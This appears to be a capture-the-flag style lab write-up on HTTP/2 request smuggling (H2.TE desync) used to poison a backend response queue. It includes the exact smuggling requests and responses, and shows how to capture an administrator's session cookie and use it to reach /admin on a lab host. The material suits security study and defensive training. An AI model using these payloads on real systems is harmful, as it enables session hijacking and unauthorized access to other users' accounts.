<h1>Response queue poisoning via HTTP Request Smuggling - FOR EDUCATIONAL PURPOSES ONLY</h1>

Response queue poisoning is an HTTP Request Smuggling exploit where an attacker's smuggled request causes a response to be placed into a shared backend connection's response queue. When a subsequent
legitimate request is processed over that connection, the frontend may associate the wrong response with it. In a successful attack, the victim can therefore receive a response generated for the attacker's request,
potentially causing unintended redirects, data exposure, or other security impacts.

<img width="695" height="534" alt="image" src="https://github.com/user-attachments/assets/6268d389-a3f8-4d6a-878f-630c2d8096c0" />

<h2>Lab Scenario</h2>

Front-End uses HTTP/2, but HTTP/2 downgrading is possible. We can achieve H2.TE Desync and smuggle requests. We will attempt to smuggle a request to poison the response queue pool and receive another user's response. The admin
user will be authenticating soon (every 10 seconds for this lab environment), let's see if we can hijack his response and steal his session cookie.

1. Verify the /admin endpoint is restricted.

<img width="1417" height="629" alt="image" src="https://github.com/user-attachments/assets/cef63425-1cd5-4a9d-808e-149fd33c06fb" />


2. Verify HTTP/2 downgrading by adding a Transfer-Encoding header and see if you can smuggle a 'SMUGGLED' prefix to the next request. Differential responses will indicate if you successfully smuggled the prefix

[REQUEST]

```
POST / HTTP/2
Host: 0a2c008a04070537800c036000580074.web-security-academy.net
Transfer-Encoding: chunked

0

SMUGGLED

```

[RESPONSE 1]

```
HTTP/2 200 OK
Content-Type: text/html; charset=utf-8
Set-Cookie: session=doeRImemuGrk6elE0UwJMRZ3wVf6J2j7; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Content-Length: 8926
```

[RESPONSE 2]

```
HTTP/2 404 Not Found
Content-Type: application/json; charset=utf-8
Set-Cookie: session=fDLpdmYOlH4vyyre0iG6yq282m1Zm9Xj; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Content-Length: 11

"Not Found"
```

**It seems our 'SMUGGLED' string is being appended to the next request. This differential response is a strong indicator that we are achieving H2.TE desync.**

3. Smuggle a request that poisons the response queue pool. Send it multiple times until you eventually get another user's response. We especially want the admin's authentication response.

<mark>We can speed this up using Burpsuite Intruder with null payloads. Otherwise, get to clicking...Or write a Python script if you're a super cool nerd.</mark>

[REQUEST]

```
POST /x HTTP/2
Host: 0a2c008a04070537800c036000580074.web-security-academy.net
Transfer-Encoding: chunked

0

GET /x HTTP/1.1
Host: 0a2c008a04070537800c036000580074.web-security-academy.net

```

[WE WILL MAINLY GET 404's AS A RESPONSE TO OUR /x FAKE PATH - ANY OTHER RESPONSE IS SOMEONE ELSES]

```
HTTP/2 404 Not Found
Content-Type: application/json; charset=utf-8
Set-Cookie: session=73hPT3U9d1CseunuC3AvgTo4Y8uVg5hP; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Content-Length: 11

"Not Found"
```

[EVENTUALLY WE GET THIS RESPONSE]

```
HTTP/2 302 Found
Location: /my-account?id=administrator
Set-Cookie: session=CQ7iqqfxEQZ4RzISz7E2aXfsDQMN62t0; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Content-Length: 0
```

<img width="1411" height="633" alt="image" src="https://github.com/user-attachments/assets/bbc0f30c-9b5e-4f22-aae7-8150bec18f5d" />


4. We can now use the admin's session cookie and reach the /admin endpoint

[REQUEST]

```
GET /admin HTTP/2
Host: 0a2c008a04070537800c036000580074.web-security-academy.net
Cookie: session=CQ7iqqfxEQZ4RzISz7E2aXfsDQMN62t0

```

[RESPONSE]

```
HTTP/2 200 OK
Content-Type: text/html; charset=utf-8
Cache-Control: no-cache
X-Frame-Options: SAMEORIGIN
Content-Length: 3314
```

<img width="1413" height="685" alt="image" src="https://github.com/user-attachments/assets/a346efb7-9f9e-4bfa-a39f-69507827c80d" />

